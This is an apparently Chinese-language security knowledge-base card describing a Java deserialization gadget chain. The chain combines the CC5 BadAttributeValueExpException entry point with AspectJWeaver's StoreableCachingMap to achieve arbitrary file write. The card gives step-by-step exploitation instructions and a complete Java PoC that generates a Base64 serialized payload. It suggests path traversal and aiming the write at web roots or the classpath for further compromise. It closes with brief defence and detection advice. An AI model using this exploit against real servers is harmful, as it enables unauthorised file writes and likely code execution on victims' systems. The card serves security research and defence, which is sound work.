---
id: web-java-deser-aspectjweaver-bave-lazymap-storeablecachingmap-file-write
title: CC5 触发器 + AspectJWeaver sink 组合链：BadAttributeValueExpException→TiedMapEntry.toString→LazyMap→StoreableCachingMap.put 任意文件写
type: scenario
domain: web
path: web/java/deserialization
technique: badattributevalueexp-tiedmapentry-lazymap-aspectjweaver-storeablecachingmap-file-write
aliases:
- AspectJWeaver 反序列化利用链
- BadAttributeValueExpException 触发 AspectJWeaver 写文件
- CC5 触发 StoreableCachingMap
tags:
- java
- deserialization
- aspectj
- aspectjweaver
- storeablecachingmap
- badattributevalue
- tied-map-entry
- lazy-map
- commons-collections
- arbitrary-file-write
- gadget
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V818
  verified_at: '2026-11-15T14:04:10+08:00'
  notes: 已对照原文全文与13张图片核对：SimpleCache$StoreableCachingMap.put→writeToPath(folder+separator+key)文件写、LazyMap.get→factory.transform→map.put、TiedMapEntry.toString→getValue、BAVE.readObject→val.toString 链与PoC(反射改val、folder=D:、key=1.txt)均与原文一致；dedup 与 HashSet 版共用 sink、与 CC5 卡共用入口，但入口+sink 组合不同，保留独立卡；原文未给受影响版本故未设 versions。
---

## 一句话结论

当目标 classpath 同时存在 `aspectjweaver` 与 commons-collections 3.x 时，可以拿 CC5 的反序列化入口 `BadAttributeValueExpException` 去驱动 AspectJ 的写文件 sink：其 `readObject` 对成员 `val` 调用 `toString`，`val` 若是 `TiedMapEntry` 则进入 `getValue→LazyMap.get→factory.transform→innerMap.put`，innerMap 换成 `SimpleCache$StoreableCachingMap` 后即把攻击者指定的字节写到 `folder/文件名`，实现反序列化到任意文件写。

## 原理

- **入口**：`javax.management.BadAttributeValueExpException.readObject` 会读取成员 `val`：`valObj` 为 null 时置空、为 String 时直接赋值；否则当 `System.getSecurityManager()==null`（或 `valObj` 为 Long/Integer/Float/Double/Byte/Short/Boolean 包装类）时调用 `valObj.toString()`，无 SecurityManager 的默认环境下任意非 String 对象都会走到 toString（与原文调试截图中的 readObject 逻辑一致）。
- **桥接**：把 `val` 设为 `TiedMapEntry(lazyMap, "1.txt")`。`TiedMapEntry.toString()` 返回 `getKey() + "=" + getValue()`，`getValue()` 即 `this.map.get(this.key)`，`map` 是构造时传入的 `LazyMap`。
- **LazyMap 求值**：`LazyMap.get(key)` 在 `!map.containsKey(key)` 时调用 `factory.transform(key)` 得到 value，然后执行 `this.map.put(key, value)`。用 `LazyMap.decorate(store, new ConstantTransformer(bytes))`，transform 直接返回固定的文件内容字节。
- **sink**：innerMap 为 `org.aspectj.weaver.tools.cache.SimpleCache$StoreableCachingMap`（私有内部类，构造器 `(String folder, int storingTimer)`，需反射实例化；它继承 HashMap 并重写 put）。`put` 把 value 强转 `byte[]`，不等于 `SimpleCache.SAME_BYTES`（`IDEM` 字符串字节）时调用 `writeToPath(key, bytes)`：`fullPath = folder + File.separator + key`，直接 `new FileOutputStream(fullPath).write(bytes)`。key 不做路径规范化，可带 `../`。
- **为什么成立**：CC5 的 `toString` 触发链只依赖 JDK 与 commons-collections 的 LazyMap/TiedMapEntry/ConstantTransformer，不依赖 `InvokerTransformer` 等常被 WAF/过滤规则关注的执行类；AspectJ 的 `StoreableCachingMap` 提供现成的「put 即写文件」实现，两段拼起来即得到完全可控的「路径 + 内容」写文件原语。

## 触发条件

- 存在可投递序列化字节的反序列化入口（`ObjectInputStream.readObject`、RMI/JMX、二次反序列化等）。
- classpath 同时有 `aspectjweaver`（提供 `SimpleCache$StoreableCachingMap`）与 commons-collections 3.x（提供 `LazyMap`、`TiedMapEntry`、`ConstantTransformer`）。
- 运行环境未设置 SecurityManager（默认即无；BAVE 仅对 String 直接赋值，非 String 且 SM 为 null 时才调用 toString）。
- 目标进程对 `folder`（构造时指定）所在目录有写权限；落盘文件名由 `TiedMapEntry` 的 key 决定，可用 `../` 穿越。

## 利用步骤

1. 确认目标依赖：`aspectjweaver` 与 commons-collections 3.x。
2. 反射实例化 `SimpleCache$StoreableCachingMap(folder, 1)`。
3. `LazyMap.decorate(storeMap, new ConstantTransformer(文件内容字节))`。
4. `TiedMapEntry(lazyMap, "文件名")`，再把它塞进 `BadAttributeValueExpException` 的 `val` 字段——构造时先传普通值（如 `1`）实例化 BAVE，再反射改写 `val`，避免构造阶段自己触发 LazyMap.get 提前写盘。
5. `writeObject` 得到 payload，Base64 编码后投递到反序列化入口。
6. 目标端反序列化 BAVE 时触发链，文件写入 `folder/文件名`；把 folder/key 指向 Web 目录、classpath 或可加载位置即可完成后续利用。

## PoC

```java
// 依赖 aspectjweaver + commons-collections 3.x
Constructor<?> con = Class.forName("org.aspectj.weaver.tools.cache.SimpleCache$StoreableCachingMap")
        .getDeclaredConstructor(String.class, int.class);
con.setAccessible(true);
HashMap map = (HashMap) con.newInstance("D:", 1);                 // folder

ConstantTransformer transform = new ConstantTransformer("21321321".getBytes(StandardCharsets.UTF_8));
Map outmap = LazyMap.decorate(map, transform);

TiedMapEntry tiedmap = new TiedMapEntry(outmap, "1.txt");          // 落盘文件名
BadAttributeValueExpException poc = new BadAttributeValueExpException(1);
Field val = Class.forName("javax.management.BadAttributeValueExpException").getDeclaredField("val");
val.setAccessible(true);
val.set(poc, tiedmap);                                             // 反射写入，避免构造期触发

ByteArrayOutputStream out = new ByteArrayOutputStream();
new ObjectOutputStream(out).writeObject(poc);
System.out.println(Base64.getEncoder().encodeToString(out.toByteArray()));
```

反序列化该 payload 后在 `D:\1.txt` 得到内容 `21321321`。

## 变体与关联

- 同一 sink 的 HashSet 触发版（ysoserial AspectJWeaver 默认入口）见 [[web-java-deser-aspectjweaver-hashset-lazymap-storeablecachingmap-file-write]]；本卡差异仅在反序列化入口：BAVE 走 `toString` 分支而非 `HashSet.readObject→HashMap.put→hashCode`。
- BAVE 入口本身在 CC5 中的标准用法见 [[web-java-deser-commonscollections-cc5-badattribute-tostring]]；本卡把其 LazyMap 的 factory 换成 ConstantTransformer(字节)、innerMap 换成 StoreableCachingMap。
- 同一 sink 的其他触发：Fury+PriorityQueue+TransformingComparator 见 [[web-java-deser-fury-priorityqueue-aspectj-jre-jar-write-rce]]；应用自带 readObject 可控 put 见 [[web-java-deserialization-app-readobject-controlled-put-aspectj-file-write]]。
- 也可以换其他触发 LazyMap.get 的入口（如 CC1/CC6 的代理/AnnotationInvocationHandler 结构）驱动同一写文件 sink。

## 检测与防御

- 依赖治理：移除不必要的 aspectjweaver 与 commons-collections 3.x。
- JEP 290 `ObjectInputFilter` 禁止 `org.aspectj.weaver.tools.cache.SimpleCache$StoreableCachingMap`、`org.apache.commons.collections.*`、`javax.management.BadAttributeValueExpException` 等类进入反序列化流。
- 权限：应用进程不可写 Web 根目录、classpath、配置目录；容器根文件系统只读。
- 检测：反序列化流量中出现 BAVE/TiedMapEntry/LazyMap/StoreableCachingMap 类名；请求后立即出现可疑文件写入（尤其带 `..` 的路径与 .jsp/.class/.jar 文件）。
